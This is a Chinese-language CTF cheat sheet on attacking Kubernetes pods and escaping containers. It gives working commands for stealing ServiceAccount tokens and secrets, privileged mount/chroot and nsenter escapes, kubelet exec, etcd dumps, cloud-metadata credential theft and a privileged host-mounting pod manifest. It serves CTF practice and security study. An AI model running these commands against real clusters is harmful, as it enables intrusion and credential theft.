---
title: CTF Misc - Kubernetes 安全与容器逃逸
categories:
  - misc
topics:
  - Kubernetes
  - RBAC
  - 容器逃逸
  - ServiceAccount
  - kubelet
  - 云原生
signals:
  - k8s
  - serviceaccount
  - kubectl
  - containerd
  - pod
load_when: 题目在 K8s Pod/容器内，需要提权、横向或逃逸到宿主机。
---

# CTF Misc - Kubernetes 安全与容器逃逸

> **适用版本**: Kubernetes 1.24–1.33、containerd 1.6+、Docker 20+
> **最后更新**: 2026-11-29
> **覆盖**: SA token、RBAC 枚举、特权 Pod 逃逸、hostPath/hostPID、kubelet/etcd、Secrets、云元数据
> **参考**: HackTricks Kubernetes、Kubernetes 官方文档、CDK

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 容器内 `/var/run/secrets/kubernetes.io/serviceaccount/token` 存在。
- 环境变量 `KUBERNETES_SERVICE_HOST`。
- 有 `kubectl`、`crictl`、`docker.sock`。
- 主机名像 `app-7d9f8c-xxxx`。

### 5 分钟检查清单

```bash
env | grep -i kube
ls -la /var/run/secrets/kubernetes.io/serviceaccount/
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
kubectl auth can-i --list 2>/dev/null
mount | grep -E "hostPath|/var/run"
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 有 SA token | 可调 API |
| `pods/exec` 权限 | 进其他 Pod |
| `hostPath` 挂载 | 可能直接读宿主机 |
| `privileged: true` | 直接逃逸 |
| `hostPID` | nsenter |
| `docker.sock` | 控制 Docker |
| 可访问 10250 | kubelet API |

## 核心知识点

### 1. ServiceAccount 与 API

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
APISERVER=https://kubernetes.default.svc
curl -k -H "Authorization: Bearer $TOKEN" $APISERVER/api/v1/namespaces/default/secrets
```

`kubectl` 需要 `--token` + `--certificate-authority` + `--server`。

### 2. RBAC 枚举

```bash
kubectl auth can-i --list
kubectl get clusterrolebinding -o wide
```

高危权限：

- `pods/exec`、`pods/create`、`secrets/get`、`serviceaccounts/token`。
- `cluster-admin`、`system:masters`。

### 3. 特权容器逃逸

若 `securityContext.privileged=true`：

```bash
# 挂载宿主机根目录
mkdir -p /mnt/host
mount /dev/sda1 /mnt/host   # 或 lsblk 找设备
chroot /mnt/host /bin/sh
```

或用 `nsenter`（hostPID）：

```bash
nsenter -t 1 -m -u -i -n -p -- /bin/sh
```

### 4. hostPath 逃逸

若挂载了 `/`、`/var/lib/docker`、`/var/lib/kubelet`、`/etc`：

- 读宿主机文件（`/etc/shadow`、`/root/.ssh`）。
- 写 `authorized_keys`。
- 通过 kubelet 的 pod 目录写 cron。

### 5. kubelet API

10250 匿名/弱认证时：

```bash
curl -k https://node:10250/pods
curl -k https://node:10250/run/<ns>/<pod>/<container> -d "cmd=id"
```

10255 只读（已废弃）。

### 6. etcd

2379 未授权：

```bash
etcdctl --endpoints=https://node:2379 get / --prefix --keys-only
# 读取 secrets
etcdctl get /registry/secrets/default/flag
```

### 7. Secrets 与镜像

- `kubectl get secret -o yaml`，base64 解码。
- 镜像仓库凭据在 `~/.docker/config.json`。
- 镜像层里可能有 flag（`docker save` 解包）。

### 8. 云元数据

Pod 内访问 `169.254.169.254` 拿节点 IAM 凭据：

```bash
curl -H "Metadata-Flavor: Google" http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
```

（AWS IMDSv1/v2、Azure、GCP 格式不同。）

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/机制层（RBAC 判定模型、ServiceAccount token 的来源、PSP 与 PSA 的语义）｜L2 实现/库层（kubectl、etcdctl、crictl、CDK 的版本行为）｜L3 工具/环境层（kubelet 默认参数、etcd 证书、云厂商 IMDS 策略、容器运行时）｜L4 题型/出题层（新集群上还剩哪些逃逸面）。
- **L1｜RBAC 判定模型与 system:masters**：仍然成立。`kubectl auth can-i --list` 的授权链、以及 `system:masters` 组绕过 RBAC 的绑定关系在 1.33 上未变，正文"先枚举能干什么再选逃逸路径"的顺序照旧；变的是 token 从哪来，不是权限模型本身。
- **L1｜Secret 型 ServiceAccount token 的自动创建**：已失效。K8s 1.24（2022-05）起新建 SA 不再自动生成 `kubernetes.io/serviceaccount` Secret，token 改为 TokenRequest 投影卷、带过期与 audience；正文 `kubectl get secret -o yaml | base64 -d` 那条在新集群上取不到内容，要改成读容器内挂载的 token 文件。
- **L1｜PodSecurityPolicy**：已失效。1.25（2022-08）移除 PSP，改为 Pod Security Admission 的 `pod-security.kubernetes.io/enforce` 标签；"查 PSP 是否允许 hostPath"这一步要换成查 namespace 标签与 PSA 级别，restricted 下 privileged、hostPath、hostPID 一律直接拒。
- **L2｜特权容器加 mount 挂宿主根分区**：条件可用。`privileged: true` 后 `mount /dev/sda1 /mnt/host` 再 chroot 的机制没变，但托管集群与 PSA restricted 默认拒绝，题里能出现说明是自建或故意放宽；判据是清单里的 `securityContext.privileged`。
- **L2｜hostPID 加 nsenter**：仍然成立。`nsenter -t 1 -m -u -i -n -p -- /bin/sh` 在 `hostPID: true` 下仍直达宿主 init 命名空间，1.33 未改这块语义；它比 mount 更稳，不依赖块设备名，是正文里最不容易失活的一条。
- **L3｜kubelet 10250 匿名访问**：窗口收窄。`--anonymous-auth` 默认 false 已多年，10250 需要 token 或客户端证书；10255 只读端口在新版本默认关闭，正文那条裸 curl 只对老集群或改过启动参数的环境成立，先看 kubelet 的启动参数再决定。
- **L3｜etcd 2379 未授权读取**：窗口收窄。用 `etcdctl` 的 `--endpoints` 直连节点 2379 再 `get / --prefix` 的读法，依赖 etcd 未开启客户端证书认证，而 kubeadm 近年模板默认开启 peer 与 client 证书；题里只在这类老模板出现，新集群先确认证书状态，别把认证失败当成路径不通。
- **L3｜云元数据 169.254.169.254**：条件可用。GCP 的 `Metadata-Flavor: Google` 头仍必需，AWS 新实例默认 IMDSv2（先 PUT 取 token 再 GET），正文的单条 curl 在 IMDSv1 关闭后直接 401；脚本要按"先探 v2 再回退"写。
- **L3｜docker.sock 与 containerd 运行时**：窗口收窄。1.24 移除 dockershim 后节点默认 containerd，挂 `docker.sock` 的题明显减少，对应考点转到 `/run/containerd/containerd.sock` 与 `crictl`；在只有 containerd 的节点上找 docker 命令是白费时间。
- **L4｜题型迁移**：窗口收窄。2023 年后"直接读 SA token 对应 Secret"基本绝迹，主流是 TokenRequest 加最小权限，考的是用挂载 token 调 API 找越权（`pods/exec`、`serviceaccounts/token`、`secrets/get`）；正文的 Checklist 要按"先 auth can-i 再选面"重排优先级。
- **验证**：`ls /var/run/secrets/kubernetes.io/serviceaccount/` 确认 token 是否以挂载文件形式存在（存在即 1.24 后的投影模型），再 `kubectl auth can-i --list` 看真实权限，最后用 `kubectl get ns -o jsonpath='{range .items[*]}{.metadata.name}{"\t"}{.metadata.labels}{"\n"}{end}'` 查是否已有 pod-security 标签，三条都过再按正文选路径。

## 攻击链与解题流程

### Step 1：确认在 Pod 内

`/.dockerenv`、`/run/.containerenv`、cgroup 内容、主机名。

### Step 2：枚举权限

SA token → `auth can-i`；挂载点；Capabilities（`capsh --print`）。

### Step 3：选逃逸路径

| 条件 | 路径 |
| --- | --- |
| privileged | mount/chroot |
| hostPID | nsenter |
| hostPath / | 直接读写 |
| docker.sock | docker run --privileged |
| kubelet 弱口令 | exec |
| 云元数据 | 云凭据 |

### Step 4：拿 flag

宿主机 `/root/flag`、`/var/lib/kubelet`、K8s Secret、云存储。

## 常见变体与绕过

- **非特权但 Capabilities**：`CAP_SYS_ADMIN` 仍可 mount。
- **只读 rootfs**：写到 emptyDir/hostPath。
- **无 kubectl**：用 curl 调 API。
- **NetworkPolicy**：走 DNS/已允许端口。
- **PodSecurity**：restricted 下找配置错误。
- **Runtime 逃逸**：runc/containerd CVE。

## 工具与脚本模板

### API 调用

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -sk -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/api/v1/namespaces/default/pods
```

### 创建特权 Pod（有 create 权限）

```bash
kubectl apply -f - <<'EOF'
apiVersion: v1
kind: Pod
metadata: {name: pwn}
spec:
  hostPID: true
  containers:
  - name: c
    image: alpine
    securityContext: {privileged: true}
    command: ["/bin/sh","-c","sleep 3600"]
    volumeMounts: [{name: h, mountPath: /host}]
  volumes: [{name: h, hostPath: {path: /}}]
EOF
```

### kubelet exec

```bash
curl -k https://node:10250/run/default/pod/container -d "cmd=cat /flag"
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 用错 API 版本 | 404 | 先 `/api`、`/apis` |
| 证书校验 | TLS 错误 | `-k`/`--insecure-skip-tls-verify` |
| RBAC 只读 | create 失败 | 换 exec/secrets |
| hostPath 只读 | 写失败 | 找可写挂载 |
| 命名空间错 | 404 | 读 SA namespace |
| 云元数据被禁 | 超时 | 检查 NetworkPolicy |

## 进阶方向

- RBAC 组合权限提权。
- Admission Controller 绕过。
- 镜像供应链与签名。
- 容器运行时 CVE 利用。

## 参考来源

- [HackTricks - Kubernetes](https://hacktricks.wiki/en/cloud/kubernetes/index.html) — 访问于 2026-11-29
- [Kubernetes 官方文档](https://kubernetes.io/zh/) — 访问于 2026-11-29
- [CDK 容器逃逸工具](https://github.com/cdk-team/CDK) — 访问于 2026-11-29
- [kubeletctl](https://github.com/cyberark/kubeletctl) — 访问于 2026-11-29
- [Peirates](https://github.com/inguardians/peirates) — 访问于 2026-11-29
